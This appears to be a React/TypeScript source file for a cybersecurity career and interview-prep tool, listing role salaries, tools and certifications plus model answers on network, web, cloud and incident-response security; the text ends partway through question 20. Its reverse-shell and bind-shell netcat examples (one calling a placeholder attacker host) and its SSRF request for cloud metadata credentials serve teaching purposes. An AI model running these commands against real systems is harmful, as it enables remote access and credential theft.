import { useState, useEffect } from 'react'
import {
  Briefcase,
  CheckCircle2,
  ChevronDown,
  ChevronUp,
  Search,
  FileText,
  Sparkles,
  HelpCircle,
  Zap,
  Award,
  TrendingUp,
  RotateCcw,
  CheckSquare,
  Square
} from 'lucide-react'

export type QuestionCategory =
  | 'NETWORKING'
  | 'DEFENSE_SOC'
  | 'WEB_SECURITY'
  | 'CLOUD_SECURITY'
  | 'CRYPTOGRAPHY'
  | 'INCIDENT_RESPONSE'
  | 'BEHAVIORAL'

export interface InterviewQuestion {
  id: string
  category: QuestionCategory
  difficulty: 'Entry Level' | 'Associate' | 'Mid Level'
  companyTag: string
  question: string
  modelAnswer: string
  keyTerms: string[]
  commonRedFlags: string
}

export interface CareerRole {
  id: string
  title: string
  salaryRange: string
  juniorSalary: string
  midSalary: string
  seniorSalary: string
  description: string
  dayInTheLife: string
  coreTools: string[]
  recommendedCerts: string[]
  prerequisites: string
}

export interface ChecklistItem {
  id: string
  title: string
  desc: string
  category: 'Portfolio' | 'Certification' | 'Interview' | 'Networking'
}

const CAREER_ROLES: CareerRole[] = [
  {
    id: 'soc-analyst',
    title: 'SOC Analyst (Tier 1 & Tier 2)',
    salaryRange: '$75,000 – $105,000 USD / year',
    juniorSalary: '$70,000 – $85,000',
    midSalary: '$90,000 – $115,000',
    seniorSalary: '$120,000 – $150,000+',
    description: 'The front-line defender of enterprise infrastructure. Monitors SIEM dashboards 24/7, triages security alerts, investigates anomalous network activity, and escalates confirmed intrusions.',
    dayInTheLife: 'Start shift reviewing unresolved high-severity ticket queue, correlate Windows Security logs with firewall drops, triage phishing email submissions from staff, and block command-and-control IP ranges.',
    coreTools: ['Splunk / Elastic SIEM', 'Wireshark', 'CrowdStrike Falcon', 'VirusTotal', 'Any.Run Sandbox', 'Suricata / Snort'],
    recommendedCerts: ['CompTIA Security+ (SY0-701)', 'Blue Team Level 1 (BTL1)', 'CompTIA CySA+'],
    prerequisites: 'Foundational networking (TCP/IP, DNS, ports), Linux CLI basics, understanding common attack vectors.'
  },
  {
    id: 'pentester',
    title: 'Junior Penetration Tester / Ethical Hacker',
    salaryRange: '$85,000 – $120,000 USD / year',
    juniorSalary: '$78,000 – $95,000',
    midSalary: '$100,000 – $130,000',
    seniorSalary: '$140,000 – $180,000+',
    description: 'Legally attacks company perimeters, web applications, and internal networks to find security weaknesses before malicious adversaries exploit them.',
    dayInTheLife: 'Conduct reconnaissance on client domains, run automated port scans, manually test web inputs for SQLi and business logic flaws, draft professional remediation reports for developers.',
    coreTools: ['Burp Suite Professional', 'Nmap', 'Metasploit Framework', 'Hashcat', 'ffuf / Gobuster', 'Kali Linux'],
    recommendedCerts: ['eLearnSecurity Junior Penetration Tester (eJPT)', 'OffSec Certified Professional (OSCP)', 'Practical Network Penetration Tester (PNPT)'],
    prerequisites: 'Deep knowledge of OWASP Top 10, scripting in Python/Bash, network protocol mechanics, privilege escalation techniques.'
  },
  {
    id: 'cloud-sec',
    title: 'Cloud Security Associate (AWS / Azure / GCP)',
    salaryRange: '$95,000 – $135,000 USD / year',
    juniorSalary: '$85,000 – $105,000',
    midSalary: '$115,000 – $145,000',
    seniorSalary: '$155,000 – $200,000+',
    description: 'Secures modern cloud-native architectures, container workloads (Docker/Kubernetes), serverless endpoints, and Identity & Access Management (IAM) permissions.',
    dayInTheLife: 'Audit AWS IAM role policies for over-privileged wildcards (*), ensure S3 buckets have public access blocked, configure GuardDuty alerts, and write automated Terraform security compliance rules.',
    coreTools: ['AWS IAM & CloudTrail', 'Terraform / OpenTofu', 'Docker & Kubernetes', 'Wiz / Prisma Cloud', 'Git / GitHub Actions'],
    recommendedCerts: ['AWS Certified Security - Specialty', 'Microsoft Certified: Azure Security Engineer (AZ-500)', 'Certified Cloud Security Professional (CCSP)'],
    prerequisites: 'Linux system administration, infrastructure as code basics, cloud IAM role-assumption concepts.'
  },
  {
    id: 'dfir',
    title: 'Digital Forensics & Incident Response (DFIR)',
    salaryRange: '$90,000 – $130,000 USD / year',
    juniorSalary: '$82,000 – $100,000',
    midSalary: '$110,000 – $140,000',
    seniorSalary: '$150,000 – $190,000+',
    description: 'The cyber detective who steps in when a breach occurs. Analyzes disk images, extracts RAM memory dumps, reconstructs attacker timelines, and discovers root cause persistence.',
    dayInTheLife: 'Preserve chain-of-custody for an encrypted ransomware server, parse Master File Table (MFT) records with KAPE, extract volatile memory artifacts with Volatility, and identify initial access vectors.',
    coreTools: ['Autopsy', 'Volatility 3', 'FTK Imager', 'KAPE', 'Velociraptor', 'YARA'],
    recommendedCerts: ['GIAC Certified Incident Handler (GCIH)', 'GIAC Certified Forensic Analyst (GCFA)', 'Certified Computer Examiner (CCE)'],
    prerequisites: 'File system internals (NTFS, ext4), Windows Registry structure, memory analysis concepts.'
  },
  {
    id: 'grc-analyst',
    title: 'Governance, Risk & Compliance (GRC) Analyst',
    salaryRange: '$80,000 – $115,000 USD / year',
    juniorSalary: '$72,000 – $90,000',
    midSalary: '$95,000 – $125,000',
    seniorSalary: '$135,000 – $170,000+',
    description: 'Bridges technical cybersecurity with enterprise business law. Evaluates third-party vendor risks, prepares companies for external SOC 2 and ISO 27001 audits, and designs security policies.',
    dayInTheLife: 'Review vendor security questionnaires, audit access control reviews with IT managers, track compliance with HIPAA / GDPR regulations, and present cyber risk dashboards to executives.',
    coreTools: ['NIST Cybersecurity Framework (CSF)', 'ISO/IEC 27001', 'SOC 2 Type II', 'OneTrust', 'ServiceNow GRC'],
    recommendedCerts: ['Certified Information Systems Auditor (CISA)', 'Certified in Risk and Information Systems Control (CRISC)', 'CompTIA Security+'],
    prerequisites: 'Understanding of organizational risk, clear business writing skills, basic knowledge of security controls.'
  }
]

const INTERVIEW_QUESTIONS: InterviewQuestion[] = [
  {
    id: 'q-01',
    category: 'NETWORKING',
    difficulty: 'Entry Level',
    companyTag: 'Google / Amazon / Cloudflare',
    question: 'Explain what happens technically from a security and networking standpoint when you type "https://example.com" into a browser and press Enter.',
    modelAnswer: `1. DNS Resolution: Browser checks local cache, then queries recursive resolver over UDP 53 to resolve "example.com" to an IPv4/IPv6 address (DNSSEC validates authenticity).
2. TCP 3-Way Handshake: Client sends TCP SYN, Server replies SYN-ACK, Client sends ACK on destination port 443.
3. TLS 1.3 Handshake: Client initiates ClientHello with supported cipher suites (e.g. TLS_AES_256_GCM_SHA384) and Diffie-Hellman key share. Server returns ServerHello, Certificate, and EncryptedExtensions. Public key cryptography establishes an ephemeral symmetric session key (Forward Secrecy).
4. HTTP Request over Encrypted Tunnel: Browser transmits encrypted HTTP GET request with security headers (HSTS, CSP).
5. Server Response & Rendering: Server processes request, returns encrypted HTTP 200 OK HTML payload, and terminates or keeps connection alive.`,
    keyTerms: ['DNSSEC', 'TCP 3-Way Handshake (SYN, SYN-ACK, ACK)', 'TLS 1.3 Handshake', 'Diffie-Hellman Ephemeral', 'Forward Secrecy', 'Symmetric Encryption'],
    commonRedFlags: 'Failing to mention the difference between asymmetric key exchange and symmetric data encryption, or forgetting DNS resolution entirely.'
  },
  {
    id: 'q-02',
    category: 'DEFENSE_SOC',
    difficulty: 'Entry Level',
    companyTag: 'CrowdStrike / Mandiant / Cisco',
    question: 'You are on shift as a Tier-1 SOC analyst at 2:00 AM. An EDR alert flags suspicious PowerShell process execution spawning from Microsoft Word, followed by outbound TCP connections to an unknown external IP on port 4444. What are your immediate actions?',
    modelAnswer: `1. Immediate Triage & Containment: Isolate the endpoint from the network via EDR software immediately to sever the command-and-control (C2) channel while preserving RAM memory state. Do NOT reboot or power off the machine (to preserve volatile memory forensics).
2. Process & Parent-Child Tree Analysis: Inspect parent process (WINWORD.EXE) spawning child process (POWERSHELL.EXE with -Enc Base64 encoded flags or -ExecutionPolicy Bypass). Decode the script.
3. Identify Indicators of Compromise (IoCs): Extract the foreign IP/domain, query internal proxy/firewall logs for any other hosts contacting that IP, and calculate SHA-256 hashes of dropped binaries.
4. User Communication & Ticket Escalation: Contact the employee to verify if they opened a macro-enabled email attachment, escalate to Tier-2 / Incident Response lead with detailed timeline, and submit malware hash to sandbox analysis.`,
    keyTerms: ['Endpoint Isolation', 'Preserve Volatile Memory (RAM)', 'Parent-Child Process Spawning', 'Living off the Land Binaries (LOLBins)', 'C2 Beaconing (Port 4444)', 'Indicators of Compromise (IoCs)'],
    commonRedFlags: 'Recommending to reboot or pull the power plug (which destroys RAM evidence), or failing to isolate the machine from lateral network movement.'
  },
  {
    id: 'q-03',
    category: 'WEB_SECURITY',
    difficulty: 'Associate',
    companyTag: 'Meta / Microsoft / Palantir',
    question: 'What is the fundamental difference between Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF), and how do you remediate both?',
    modelAnswer: `• Fundamental Difference:
  - XSS exploits the user's trust in a vulnerable application by executing malicious JavaScript in their browser context (stealing cookies, tokens, or modifying DOM).
  - CSRF exploits the server's trust in the victim's authenticated browser by tricking them into submitting unauthorized state-changing requests (transferring money, changing passwords) while their valid session cookies are automatically attached.

• Remediation Strategies:
  - For XSS: Apply context-aware HTML entity encoding on all reflected output, sanitize rich inputs with libraries like DOMPurify, and deploy a strict Content-Security-Policy (CSP) with script nonces.
  - For CSRF: Implement unique anti-CSRF challenge tokens (Synchronizer Token Pattern), configure cookies with "SameSite=Strict" or "SameSite=Lax", and require re-authentication for critical transactions.`,
    keyTerms: ['Context-Aware Encoding', 'DOMPurify', 'Content-Security-Policy (CSP)', 'SameSite Cookie Attribute', 'Anti-CSRF Tokens', 'State-Changing Requests'],
    commonRedFlags: 'Confusing XSS and CSRF, or claiming HTTPS alone protects against CSRF or XSS (it does not).'
  },
  {
    id: 'q-04',
    category: 'CRYPTOGRAPHY',
    difficulty: 'Entry Level',
    companyTag: 'Apple / IBM Security / DoD',
    question: 'Why should passwords never be stored using fast cryptographic hash functions like MD5 or SHA-256? What should you use instead, and why?',
    modelAnswer: `MD5, SHA-1, and standard SHA-256 are designed for speed in integrity verification (checksumming gigabytes of data in seconds). Because modern consumer GPUs can compute billions of SHA-256 hashes per second, offline brute-force and rainbow table attacks can crack unsalted or salted passwords in minutes.

Instead, passwords must be stored using dedicated password-hashing functions with:
1. Work Factor / Cost Parameter: Intentionally slow down computation (e.g., bcrypt, Argon2id, PBKDF2, scrypt).
2. Unique Cryptographic Salt: Prevents rainbow tables and ensures two identical passwords produce completely different hash outputs.
3. Memory Hardness: Algorithms like Argon2id require substantial RAM memory, severely crippling GPU and ASIC parallel hardware cracking farms.`,
    keyTerms: ['Work Factor / Adaptive Cost', 'Argon2id', 'bcrypt', 'Cryptographic Salt', 'Rainbow Tables', 'GPU / ASIC Resistance'],
    commonRedFlags: 'Recommending MD5 with a salt, or suggesting encrypting passwords with reversible AES rather than one-way hashing.'
  },
  {
    id: 'q-05',
    category: 'BEHAVIORAL',
    difficulty: 'Entry Level',
    companyTag: 'Deloitte / PwC / JPMorgan Chase',
    question: 'How would you explain the business risk of a critical zero-day vulnerability to a non-technical C-Suite executive who wants to delay patching because it requires 2 hours of website downtime?',
    modelAnswer: `1. Translate Technical Severity into Business Impact: Avoid overwhelming with technical jargon (CVE numbers, memory corruption). Focus on financial loss, reputational damage, and customer trust.
2. Quantify the Cost of Action vs Inaction: "While taking the system offline for 2 hours during low-traffic maintenance costs approximately $15,000 in delayed transactions, leaving this zero-day unpatched exposes the company to an estimated $3.5M average data breach fine, regulatory penalties under GDPR/CCPA, and potential days of unplanned catastrophic ransomware outage."
3. Propose a Phased Compromise: Offer proactive risk mitigations such as temporary WAF virtual patching rules, scheduling the 2-hour downtime during the lowest traffic window (e.g. 2:00 AM on Sunday), and maintaining hot backups on standby.`,
    keyTerms: ['Business Impact Analysis (BIA)', 'Risk vs Reward', 'Virtual Patching (WAF)', 'Regulatory Fines (GDPR/CCPA)', 'Off-Peak Maintenance Window'],
    commonRedFlags: 'Arguing aggressively with management, using overly dense technical jargon, or blindly accepting unacceptable security risks without documenting them.'
  },
  {
    id: 'q-06',
    category: 'WEB_SECURITY',
    difficulty: 'Associate',
    companyTag: 'Netflix / Cloudflare / Stripe',
    question: 'Explain Server-Side Request Forgery (SSRF) and how an attacker can leverage it against cloud metadata services (e.g., AWS IMDS). How do you remediate it?',
    modelAnswer: `• Mechanics:
SSRF occurs when a web application accepts a user-supplied URL and makes an HTTP/TCP request on behalf of the server without adequate validation. In cloud environments, attackers query the link-local Instance Metadata Service (169.254.169.254) to extract temporary IAM role credentials, user data, and private certificates.

• Attack Example:
Submitting: http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role yields AccessKeyId, SecretAccessKey, and Token (Capital One breach vector).

• Defense & Remediation:
1. Enforce AWS IMDSv2: Requires session-oriented token exchange via PUT request with a Hop Limit of 1 (blocking non-root container relay).
2. Strict Allowlist Validation: Validate protocol (strictly https:), hostname, and resolve IP to verify it is not in RFC 1918 private space or 169.254.0.0/16 before fetching.
3. Network Egress Filtering: Block link-local addresses at the host or container network policy level.`,
    keyTerms: ['SSRF', 'IMDSv1 vs IMDSv2', 'Link-Local 169.254.169.254', 'Hop Limit', 'DNS Rebinding', 'Egress Firewall Rules'],
    commonRedFlags: 'Relying solely on string regex blacklist checks (e.g. searching for "169.254" which can be bypassed with hex 0xa9fea9fe or decimal encoding).'
  },
  {
    id: 'q-07',
    category: 'CLOUD_SECURITY',
    difficulty: 'Associate',
    companyTag: 'AWS / Capital One / Datadog',
    question: 'How does AWS IAM Role Assumption work via STS (Security Token Service), and what are the security risks of over-permissive trust policies?',
    modelAnswer: `• Architecture:
1. An identity (user, service, external account) calls sts:AssumeRole providing the Target Role ARN.
2. STS checks the Role Trust Policy (which specifies who is allowed to assume the role).
3. If approved, STS returns temporary credentials valid for 15 min to 12 hours (AccessKeyId, SecretAccessKey, SessionToken).

• Security Risks:
1. Wildcard Principals: Setting "Principal": "*" allows any AWS account to assume the role if they discover the ARN.
2. Confused Deputy Attack: If a third-party SaaS assumes your role without checking an unique ExternalId, an attacker can trick the third party into acting on your behalf.
3. Privilege Escalation: Overly broad iam:PassRole or sts:AssumeRole permissions allow an attacker with low privileges to escalate to full AdministratorAccess.`,
    keyTerms: ['STS AssumeRole', 'Trust Policy vs Permissions Policy', 'Temporary Credentials', 'Confused Deputy & ExternalId', 'iam:PassRole'],
    commonRedFlags: 'Confusing IAM user permanent credentials with role temporary tokens, or not knowing what the Confused Deputy problem is.'
  },
  {
    id: 'q-08',
    category: 'DEFENSE_SOC',
    difficulty: 'Mid Level',
    companyTag: 'Microsoft / CrowdStrike / FireEye',
    question: 'What is Kerberoasting in an Active Directory domain, how is it executed, and how do defenders detect and mitigate it?',
    modelAnswer: `• Mechanics:
Any valid domain user can request a Kerberos Ticket Granting Service (TGS) ticket from the Key Distribution Center (Domain Controller) for any service that has a registered Service Principal Name (SPN). The TGS ticket is encrypted using the password hash of the service account hosting that SPN. The attacker exports the ticket from memory and cracks it offline using Hashcat (Kerberos 5 TGS-REP etype 23).

• Detection:
- Monitor Windows Event ID 4769 (A Kerberos service ticket was requested) where Encryption Type is 0x17 (RC4-HMAC) or abnormal spikes of TGS requests across multiple services.
- Deploy "Honey SPN" accounts with alert triggers on any ticket requests.

• Mitigation:
- Use Group Managed Service Accounts (gMSA) which have 120-character random passwords rotated automatically by Windows.
- Enforce AES-256 Kerberos encryption and deprecate RC4.
- Require service accounts to have complex passwords with 30+ characters if gMSA cannot be used.`,
    keyTerms: ['Service Principal Name (SPN)', 'TGS Ticket', 'RC4 (0x17) vs AES-256', 'gMSA', 'Event ID 4769', 'Offline Brute Force'],
    commonRedFlags: 'Thinking Kerberoasting requires administrative privileges (any standard domain user can execute it).'
  },
  {
    id: 'q-09',
    category: 'NETWORKING',
    difficulty: 'Entry Level',
    companyTag: 'Cisco / Palo Alto Networks / Arista',
    question: 'Explain the difference between TCP and UDP. What are the three port states returned by Nmap (Open, Closed, Filtered), and what network packet responses cause them?',
    modelAnswer: `• TCP vs UDP:
  - TCP is connection-oriented, reliable, and uses sequence numbers and windowing (3-way handshake).
  - UDP is connectionless, lightweight, and does not guarantee delivery or packet ordering.

• Nmap Port States (TCP SYN Scan / -sS):
  1. Open: Target responds with a TCP SYN-ACK packet, indicating a service is actively listening.
  2. Closed: Target responds with a TCP RST-ACK packet, indicating the host is up but no service is bound to that port.
  3. Filtered: No response is received (timeout), or the scanner receives an ICMP type 3 unreachable packet (codes 1, 2, 3, 9, 10, or 13). This indicates an intermediate firewall, router ACL, or host firewall is dropping packets.`,
    keyTerms: ['TCP SYN-ACK (Open)', 'TCP RST-ACK (Closed)', 'ICMP Unreachable (Filtered)', 'Stateful Firewall Packet Dropping', 'TCP Half-Open Scan (-sS)'],
    commonRedFlags: 'Thinking "Filtered" means closed. Filtered means Nmap could not determine because packets were blocked by a firewall.'
  },
  {
    id: 'q-10',
    category: 'INCIDENT_RESPONSE',
    difficulty: 'Associate',
    companyTag: 'Mandiant / Kroll / Deloitte',
    question: 'A critical Windows Domain Controller shows indicators of a ransomware outbreak. Walk through the 6 stages of the NIST Incident Response Framework to resolve the crisis.',
    modelAnswer: `1. Preparation: Verify pre-configured immutable/air-gapped backups, ensure out-of-band communication channels (Signal/private bridge) are active, and have forensics jump kits ready.
2. Detection & Analysis: Identify the ransomware variant (extension, ransom note, ransom ID). Correlate logs to find patient zero, identify initial access vector (phishing, exposed RDP, exploitation), and scope lateral spread.
3. Containment: Short-term: Disconnect affected subnets and isolate domain controllers at switch/VLAN level without powering off machines. Long-term: Reset all domain administrator passwords and KRBTGT account password twice.
4. Eradication: Remove malware persistence mechanisms (scheduled tasks, WMI subscriptions, backdoored DLLs). Rebuild infected domain controllers from trusted clean golden images.
5. Recovery: Restore databases and directory services from verified clean immutable backups prior to initial compromise date. Monitor traffic closely with enhanced EDR telemetry.
6. Lessons Learned: Conduct post-incident debrief, update security controls, patch vulnerabilities, and revise the playbook.`,
    keyTerms: ['NIST SP 800-61', 'KRBTGT Password Reset (x2)', 'Patient Zero', 'Immutable Backups', 'Out-of-Band Communication', 'Containment vs Eradication'],
    commonRedFlags: 'Paying the ransom as step one, or resetting the KRBTGT password only once (which fails to invalidate existing Golden Tickets).'
  },
  {
    id: 'q-11',
    category: 'CRYPTOGRAPHY',
    difficulty: 'Associate',
    companyTag: 'Google / Cloudflare / Signal',
    question: 'What is Perfect Forward Secrecy (PFS), and why was static RSA key exchange deprecated in TLS 1.3?',
    modelAnswer: `• Perfect Forward Secrecy (PFS):
PFS ensures that session keys used to encrypt traffic are ephemeral and unique to each session. If an attacker records encrypted network traffic for months and later compromises the server's long-term private key, they still cannot decrypt the recorded past sessions.

• Deprecation of Static RSA in TLS 1.3:
In static RSA key exchange (TLS 1.2 and earlier), the client encrypts a pre-master secret using the server's public key. If the server's private key is ever stolen or subpoenaed, all historical recorded sessions can be decrypted retrospectively.

TLS 1.3 mandates Ephemeral Diffie-Hellman (ECDHE/DHE) for key exchange, generating throwaway keys per session, guaranteeing Forward Secrecy.`,
    keyTerms: ['Perfect Forward Secrecy (PFS)', 'Ephemeral Diffie-Hellman (ECDHE)', 'Pre-Master Secret', 'Retrospective Decryption', 'TLS 1.3 RFC 8446'],
    commonRedFlags: 'Claiming RSA is broken or insecure for digital signatures. RSA was deprecated in TLS 1.3 for key exchange, not for certificate signing.'
  },
  {
    id: 'q-12',
    category: 'WEB_SECURITY',
    difficulty: 'Entry Level',
    companyTag: 'HackerOne / Bugcrowd / Airbnb',
    question: 'What is an Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization (BOLA), and how do you design APIs to prevent it?',
    modelAnswer: `• Definition:
IDOR/BOLA occurs when an application receives an identifier (e.g. /api/invoices/1042) from a user and accesses the database directly with that ID without validating whether the currently authenticated user has authorization to view or edit that specific record.

• Attack Scenario:
Learner 5 logs in, inspects network traffic, changes request URL to /api/invoices/1041, and successfully views another customer's confidential financial document (horizontal privilege escalation).

• Remediation:
1. Server-Side Contextual Authorization: Always check ownership against session user ID in the query:
   \`WHERE id = inputId AND userId = session.userId\`
2. Use Unpredictable Non-Sequential Identifiers: Use UUIDv4 or NanoID instead of auto-incrementing integers (1, 2, 3) to stop automated ID enumeration.
3. Implement RBAC / ABAC Guards: Apply declarative middleware checking resource access policies before hitting the controller.`,
    keyTerms: ['IDOR / BOLA (OWASP API #1)', 'Horizontal vs Vertical Privilege Escalation', 'Session-Based Ownership Verification', 'UUIDv4 vs Incremental IDs'],
    commonRedFlags: 'Believing that hiding links in the UI or obfuscating ID parameters with Base64 is sufficient security (security through obscurity).'
  },
  {
    id: 'q-13',
    category: 'NETWORKING',
    difficulty: 'Entry Level',
    companyTag: 'Cloudflare / Akamai / F5',
    question: 'What is ARP Spoofing / ARP Poisoning, at what layer of the OSI model does it operate, and what switch security controls stop it?',
    modelAnswer: `• Mechanics:
Address Resolution Protocol (ARP) operates at Layer 2 (Data Link Layer) to map IP addresses to MAC hardware addresses. Because traditional ARP is stateless and has no authentication, an attacker can broadcast unsolicited Gratuitous ARP replies stating that the Default Gateway's IP address now maps to the Attacker's MAC address. This redirects all local subnet traffic through the attacker's machine (Man-in-the-Middle).

• Switch Security Controls:
1. Dynamic ARP Inspection (DAI): Enterprise switches intercept all ARP requests and replies on untrusted ports, validating them against the DHCP Snooping Binding Database.
2. DHCP Snooping: Drops rogue DHCP server offers and records valid IP-to-MAC-to-Port bindings.
3. Static ARP Tables & 802.1X Port Authentication: Restricts unverified physical devices from joining the VLAN.`,
    keyTerms: ['Layer 2 Data Link', 'Gratuitous ARP', 'Man-in-the-Middle (MitM)', 'Dynamic ARP Inspection (DAI)', 'DHCP Snooping Binding Table'],
    commonRedFlags: 'Confusing ARP spoofing (Layer 2 local segment) with DNS spoofing (Layer 7 application).'
  },
  {
    id: 'q-14',
    category: 'CLOUD_SECURITY',
    difficulty: 'Associate',
    companyTag: 'Google Cloud / Shopify / Docker',
    question: 'What are common container escape vectors in Docker and Kubernetes, and what hardening techniques prevent them?',
    modelAnswer: `• Common Container Escape Vectors:
1. Privileged Container Flag (--privileged): Disables all Linux capabilities restrictions and exposes all host devices to the container root.
2. Dangerous Volume Mounts: Mounting the host root (/) or docker.sock (/var/run/docker.sock) inside a container allows the container to spin up sibling containers with root host access.
3. Kernel Exploits: Missing Linux kernel patches (Dirty COW, Dirty Pipe) allowing unprivileged container processes to escape to host kernel space.

• Hardening Techniques:
1. Run as Non-Root: Specify USER 10001 in Dockerfile; never run container processes as UID 0.
2. Read-Only Root Filesystem: Enforce readOnlyRootFilesystem: true with ephemeral tmpfs mounts for temp writes.
3. Drop Capabilities: Use cap_drop: ["ALL"] and add back only minimal necessary capabilities (e.g. NET_BIND_SERVICE).
4. Enforce AppArmor / Seccomp Profiles & Pod Security Standards (Restricted Profile in Kubernetes).`,
    keyTerms: ['Container Escape', '--privileged', 'docker.sock Mount', 'Linux Capabilities (cap_drop)', 'Rootless Containers', 'Pod Security Standards'],
    commonRedFlags: 'Assuming containers provide the same hardware-level isolation as hypervisor virtual machines (VMs share the host kernel).'
  },
  {
    id: 'q-15',
    category: 'DEFENSE_SOC',
    difficulty: 'Entry Level',
    companyTag: 'Rapid7 / Tenable / Splunk',
    question: 'Which specific Windows Security Event IDs are most critical when hunting for adversary lateral movement across an enterprise network?',
    modelAnswer: `1. Event ID 4624 (Successful Logon):
   - Type 3 (Network Logon): Indicates remote access via SMB, PsExec, or WMI.
   - Type 10 (RemoteInteractive): Indicates direct Remote Desktop Protocol (RDP) session.
2. Event ID 4625 (Failed Logon): High spikes indicate password spraying, dictionary attacks, or brute force attempts.
3. Event ID 4672 (Special Privileges Assigned): Logged immediately when an account with administrative rights (SeDebugPrivilege, SeBackupPrivilege) authenticates.
4. Event ID 7045 / 4697 (A service was installed): Classic persistence and remote execution vector used by tools like PsExec and Cobalt Strike (Service Control Manager).
5. Event ID 4688 (Process Creation) with Command Line Auditing enabled: Captures full CLI command arguments executed by attackers.`,
    keyTerms: ['Event ID 4624 (Logon Type 3 vs 10)', 'Event ID 4625', 'Event ID 7045 (New Service)', 'Event ID 4688 (Process CommandLine)', 'Lateral Movement Hunting'],
    commonRedFlags: 'Only knowing Event ID 4624 without knowing the difference between Logon Type 2 (Interactive Console), Type 3 (Network), and Type 10 (RDP).'
  },
  {
    id: 'q-16',
    category: 'WEB_SECURITY',
    difficulty: 'Associate',
    companyTag: 'GitHub / Uber / Lyft',
    question: 'Explain the three types of SQL Injection (In-Band, Error-Based, and Blind). Why is parameterized prepared statement the only foolproof mitigation?',
    modelAnswer: `• SQLi Variants:
1. In-Band (Classic / UNION-based): Attacker appends a UNION SELECT payload and extracts database records directly into the reflected HTTP response.
2. Error-Based: Attacker triggers intentional database syntax or conversion errors (e.g., CAST) that echo database table and version data in the error message.
3. Blind (Inferential): The application shows no data or errors.
   - Boolean-Based Blind: Attacker asks TRUE/FALSE questions and observes differences in HTTP status codes or page content.
   - Time-Based Blind: Attacker executes database sleep functions (pg_sleep(5), WAITFOR DELAY) and measures network response latency to extract data character by character.

• Why Parameterization is Foolproof:
Parameterized queries pre-compile the SQL query structure into an Abstract Syntax Tree (AST) on the database engine. User inputs are treated strictly as data literals at a separate memory binding stage, ensuring user input can NEVER alter the query execution logic regardless of quotes or semicolons.`,
    keyTerms: ['UNION-Based', 'Boolean Blind vs Time Blind', 'Parameterized Queries', 'Abstract Syntax Tree (AST)', 'Prepared Statements'],
    commonRedFlags: 'Recommending regex search-and-replace of quotes or dangerous keywords (which can be bypassed with encoding or nesting).'
  },
  {
    id: 'q-17',
    category: 'INCIDENT_RESPONSE',
    difficulty: 'Associate',
    companyTag: 'Mandiant / SANS / DoD',
    question: 'Compare a Bind Shell, a Reverse Shell, and a Web Shell from an attack execution and network perimeter defense perspective.',
    modelAnswer: `• Bind Shell:
The attacker forces the victim machine to open a listening port (e.g. nc -lvp 4444 -e /bin/bash).
- Perimeter Defense: Ineffective against modern corporate networks because perimeter firewalls and NAT drop inbound connection attempts to random high ports.

• Reverse Shell:
The victim machine initiates an outbound TCP connection back to the attacker's public IP listener (e.g. nc attacker.com 443 -e /bin/sh).
- Perimeter Defense: Highly effective because enterprise firewalls commonly allow outbound traffic on standard ports (80, 443). Mitigated with egress firewall filtering and proxy SSL inspection.

• Web Shell:
A script file (PHP, ASPX, JSP) uploaded into a public web server directory that executes commands via standard HTTP GET/POST requests.
- Perimeter Defense: Completely blends in with normal HTTP/HTTPS traffic. Detected via file integrity monitoring (FIM), endpoint process monitoring (web server spawning cmd.exe), and WAF anomaly detection.`,
    keyTerms: ['Bind Shell vs Reverse Shell', 'Web Shell (PHP/ASPX)', 'Egress Filtering', 'File Integrity Monitoring (FIM)', 'Firewall Traversal'],
    commonRedFlags: 'Claiming web shells require special high ports to operate (they execute over existing port 80/443 web traffic).'
  },
  {
    id: 'q-18',
    category: 'CRYPTOGRAPHY',
    difficulty: 'Entry Level',
    companyTag: 'Visa / Mastercard / Stripe',
    question: 'What is Authenticated Encryption with Associated Data (AEAD), such as AES-256-GCM, and why is it superior to AES in CBC mode?',
    modelAnswer: `• Definition & Superiority:
AEAD combines symmetric confidentiality (encryption) with cryptographic authenticity and integrity verification in a single atomic primitive.

• The Vulnerability of AES-CBC:
In CBC mode without an authenticated MAC, ciphertext can be altered in transit. Attackers exploit subtle server error message differences to execute Padding Oracle Attacks (e.g. POODLE) to decrypt ciphertext without knowing the key. Furthermore, CBC is susceptible to bit-flipping attacks.

• AES-256-GCM (Galois/Counter Mode):
Produces a ciphertext AND a 128-bit Authentication Tag. If any single byte of the ciphertext or associated metadata is modified, the authentication check fails instantly before decryption is attempted, completely eliminating padding oracle vulnerabilities.`,
    keyTerms: ['AEAD', 'AES-256-GCM', 'Authentication Tag', 'Padding Oracle Attack', 'Bit-Flipping Attacks', 'Integrity + Confidentiality'],
    commonRedFlags: 'Believing that encryption automatically provides integrity (it does not unless an authentication tag/HMAC is verified).'
  },
  {
    id: 'q-19',
    category: 'BEHAVIORAL',
    difficulty: 'Entry Level',
    companyTag: 'Amazon / Salesforce / IBM',
    question: 'During an authorized penetration test or vulnerability scan, an automated tool crashes a critical client production server. What are your actions in the next 15 minutes?',
    modelAnswer: `1. Immediate Cease Fire: Immediately stop all scanning tools, scripts, and manual testing against the target environment.
2. Notify Authorized Emergency Contact: Call and email the designated client Technical Contact listed in the Rules of Engagement (ROE) document. State calmly: "During our scheduled assessment, we observed that service X went offline at timestamp Y. We have immediately halted all activity."
3. Provide Technical Diagnostic Data: Supply the exact IP address, port, payload, and tool command string executed at the moment of the crash to help client sysadmins quickly diagnose whether it was a resource exhaustion or kernel panic.
4. Assist in Restoration: Offer support in inspecting logs while strictly following client directions.
5. Post-Incident Documentation: Record all events with precise millisecond timestamps, document the vulnerability that caused the crash, and recommend long-term architectural stability patches.`,
    keyTerms: ['Rules of Engagement (ROE)', 'Emergency Contact Escalation', 'Immediate Cease of Activity', 'Precise Payload Disclosure', 'Timeline Documentation'],
    commonRedFlags: 'Trying to fix the server yourself without telling the client, pretending nothing happened, or continuing testing.'
  },
  {
    id: 'q-20',
    category: 'BEHAVIORAL',
    difficulty: 'Entry Level',
    companyTag: 'Microsoft / Google / CrowdStrike',
    question: 'How do you personally stay current with rapidly evolving cybersecurity threats, vulnerabilities, and exploitation techniques?',
    modelAnswer: `1. Official Intelligence Feeds:
   - CISA Known Exploited Vulnerabilities (KEV) Catalog for actively weaponized CVEs.
   - NIST National Vulnerability Database (NVD) and Vendor Security Bulletins (Microsoft Patch Tuesday, Apple Security).
2. Industry Research & Telemetry Reports:
   - Mandiant M-Trends Report, CrowdStrike Global Threat Report, and Verizon DBIR for threat actor TTP trends.
   - SANS Internet Storm Center Daily Stormcast podcast for 5-minute morning threat briefings.
3. Hands-On Practice & Labs:
